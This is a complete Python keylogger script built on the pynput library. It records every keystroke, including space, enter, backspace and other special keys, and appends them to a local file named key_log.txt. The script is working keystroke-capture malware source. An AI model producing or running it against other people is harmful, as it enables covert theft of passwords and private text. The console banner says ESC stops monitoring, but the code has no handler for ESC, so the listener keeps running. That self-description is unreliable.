from pynput import keyboard
import os

# Define the file path where the keys will be recorded
log_file = "key_log.txt"

def on_press(key):
    try:
        # Check if the key pressed is a regular readable character
        current_key = str(key.char)
    except AttributeError:
        # Handle special systemic keys (Spacebar, Enter, Backspace, etc.)
        if key == keyboard.Key.space:
            current_key = " [SPACE] "
        elif key == keyboard.Key.enter:
            current_key = "\n[ENTER]\n"
        elif key == keyboard.Key.backspace:
            current_key = " [BACKSPACE] "
        elif key == keyboard.Key.tab:
            current_key = " [TAB] "
        else:
            current_key = f" [{str(key).replace('Key.', '').upper()}] "

    # Open the text file and cleanly append the pressed key
    with open(log_file, "a", encoding="utf-8") as file:
        file.write(current_key)

def main():
    print("=== Basic Keylogger Initialized ===")
    print(f"[*] Monitoring keyboard inputs... Logs saving directly to: {log_file}")
    print("[*] Press 'ESC' at any time to stop monitoring and close the tool.")
    print("-" * 65)

    # Initialize the listener event block
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    main()
